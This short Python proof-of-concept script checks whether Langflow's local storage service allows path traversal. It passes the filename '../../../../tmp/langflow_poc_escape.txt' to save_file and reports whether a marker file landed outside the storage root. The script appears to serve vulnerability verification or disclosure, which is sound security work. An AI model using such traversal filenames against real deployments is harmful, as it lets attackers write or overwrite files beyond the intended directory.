import asyncio
from pathlib import Path
from types import SimpleNamespace

from langflow.services.storage.local import LocalStorageService


class SettingsService:
    settings = SimpleNamespace(config_dir="/tmp/langflow_poc_data")


async def main() -> None:
    svc = LocalStorageService(SimpleNamespace(), SettingsService())
    target = Path("/tmp/langflow_poc_escape.txt")
    target.unlink(missing_ok=True)

    # The upload path only checks the file extension. `..` segments in the
    # user-controlled filename escape the per-flow directory.
    await svc.save_file("flow1", "../../../../tmp/langflow_poc_escape.txt", b"pwned")

    if target.exists() and target.read_bytes() == b"pwned":
        print("VULNERABLE: wrote outside the storage root:", target)
    else:
        print("NOT VULNERABLE: escape file missing")


if __name__ == "__main__":
    asyncio.run(main())
